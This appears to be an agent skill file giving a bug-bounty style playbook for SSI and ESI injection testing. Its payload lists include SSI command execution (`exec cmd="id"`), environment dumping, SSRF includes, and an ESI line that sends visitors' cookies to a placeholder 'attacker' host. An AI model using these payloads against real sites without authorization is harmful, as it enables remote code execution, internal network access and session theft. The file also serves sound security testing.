---
name: server-side-include-injection
description: "SSI / ESI injection testing. Use when reflected input lands in pages parsed for Server-Side Includes, or passes through a caching surrogate that evaluates Edge Side Includes."
metadata:
  user-invocable: "true"
---

# Server Side Include Injection (SSI / ESI)

## Shortcut
If reflected input is processed by an SSI-enabled server (.shtml, Apache/Nginx SSI), inject `<!--#echo var="DATE_LOCAL" -->`, then on Apache `<!--#exec cmd="id" -->`. nginx has no exec, and Apache has none with `IncludesNOEXEC`. If a caching surrogate (Varnish/Squid/Fastly/Akamai) is in front, inject ESI tags (`<esi:include src=...>`) for SSRF/XSS/cookie theft.

## Detection
- Inject `<!--#echo var="DATE_LOCAL" -->`; if the response shows the server date, SSI executes.
- ESI without a callback: `hell<!--esi-->o` comes back as `hello`. Compare `hell<!--x-->o`: a filter that removes all comments does it too.
- ESI: inject `<esi:include src="http://<collab>/">`; a callback confirms ESI processing (surrogate may need `Surrogate-Control: content="ESI/1.0"`).

## Payloads
SSI:
```
<!--#echo var="DATE_LOCAL" -->                 # confirm
<!--#printenv -->                              # env/secrets
<!--#include virtual="/server-status" -->      # a page only the server may see
<!--#exec cmd="id" -->                         # RCE
```
`include file=` takes no absolute path and no `../` in Apache: `/etc/passwd` can't work there.

ESI (via caching surrogate):
```
<esi:include src=http://<collab>/>             # SSRF/blind detect
<esi:include src=http://attacker/xss.html>     # XSS
<esi:include src=http://attacker/?c=$(HTTP_COOKIE)>   # cookie theft (Squid/Akamai)
<esi:include src="secret.txt">                 # file include
<!--esi $add_header('Location','http://attacker') -->
```

## Bypasses
- ESI acts only on pages that the cache parses: test through the CDN, not at the origin. `$(HTTP_COOKIE)` works in Squid and Akamai; Varnish and Fastly know no variables and fetch only hosts they have set up.
- SSI blocked but ESI surrogate present (or vice versa) — test both.
- Surrogate ignores ESI unless upstream signals it -> see if you can inject the `Surrogate-Control` response header (via another bug).

## Escalation & Impact
- SSI `exec` -> RCE on the web server. ESI -> SSRF to internal services, XSS, session-cookie theft, cache poisoning for all users.

## Proof
- SSI: the server's date, then the line of `id`. ESI: the callback from the cache's address, or your test account's cookie at your host. Use an address with a parameter nobody else uses, so that no other visitor gets the page.

## Do not report
- The tag shown, escaped or simply removed: nothing was carried out.
- `<esi:include>` gone from the page but no call and no content: a filter may have cut it.

## Tools
- [SSTImap](https://github.com/vladko312/SSTImap) (`-e SSI` / `--legacy`), Collaborator/interactsh for ESI callbacks.

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Include%20Injection
- https://gosecure.ai/blog/2018/04/03/beyond-xss-edge-side-include-injection/
